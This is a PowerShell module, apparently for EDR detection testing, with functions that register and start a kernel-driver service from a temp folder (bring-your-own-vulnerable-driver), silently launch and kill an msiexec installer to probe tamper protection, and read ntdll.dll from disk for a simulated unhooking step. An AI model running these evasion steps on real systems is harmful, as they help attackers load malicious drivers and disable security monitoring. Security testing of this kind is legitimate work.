function Invoke-BYOVD {
    Param([string]$DriverName = "VulnerableDriverSim")
    
    Write-Host "[Evasion] Initiating REAL BYOVD Chain..." -ForegroundColor Red
    
    $DriverPath = "C:\Windows\Temp\$DriverName.sys"
    # Note: User must provide a real vulnerable .sys file in the VM for this to fully load.
    # Here we perform the service registration which triggers EDR.
    
    Write-Host "[Evasion] Registering kernel service: $DriverName" -ForegroundColor Gray
    New-Service -Name $DriverName -BinaryPathName $DriverPath -ServiceType KernelDriver -StartType Manual -ErrorAction SilentlyContinue
    Start-Service -Name $DriverName -ErrorAction SilentlyContinue
    
    # Simulate IOCTL via direct registry if service fails
    Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\$DriverName" -Name "Type" -Value 1 -ErrorAction SilentlyContinue 
}

function Invoke-BYOI {
    Write-Host "[Evasion] Initiating REAL BYOI (Installer Hijack) Experiment..." -ForegroundColor Red
    
    # This will actually attempt to launch msiexec.
    # In a real test, the user should have an installer ready.
    Write-Host "[Evasion] Spawning msiexec to test Tamper Protection latency..." -ForegroundColor Gray
    Start-Process msiexec.exe -ArgumentList "/i C:\Windows\Temp\installer.msi /quiet" -WindowStyle Hidden -ErrorAction SilentlyContinue
    Start-Sleep -Seconds 1
    taskkill /F /IM msiexec.exe 2>$null
}

function Simulate-Unhooking {
    Write-Host "[Evasion] Initiating User-land Unhooking Sequence..." -ForegroundColor Red
    
    # We will simulate the READ of ntdll from disk.
    # Actual memory patching requires C#-style P/Invoke which is best for EDR testing.
    Write-Host "[Evasion] Reading Clean NTDLL from C:\Windows\System32\ntdll.dll" -ForegroundColor Gray
    $bytes = [System.IO.File]::ReadAllBytes("C:\Windows\System32\ntdll.dll")
    
    Write-Host "[Evasion] In-memory restoration of hooks (Simulated Memory Patch)" -ForegroundColor Green
}

Export-ModuleMember -Function Invoke-BYOVD, Invoke-BYOI, Simulate-Unhooking
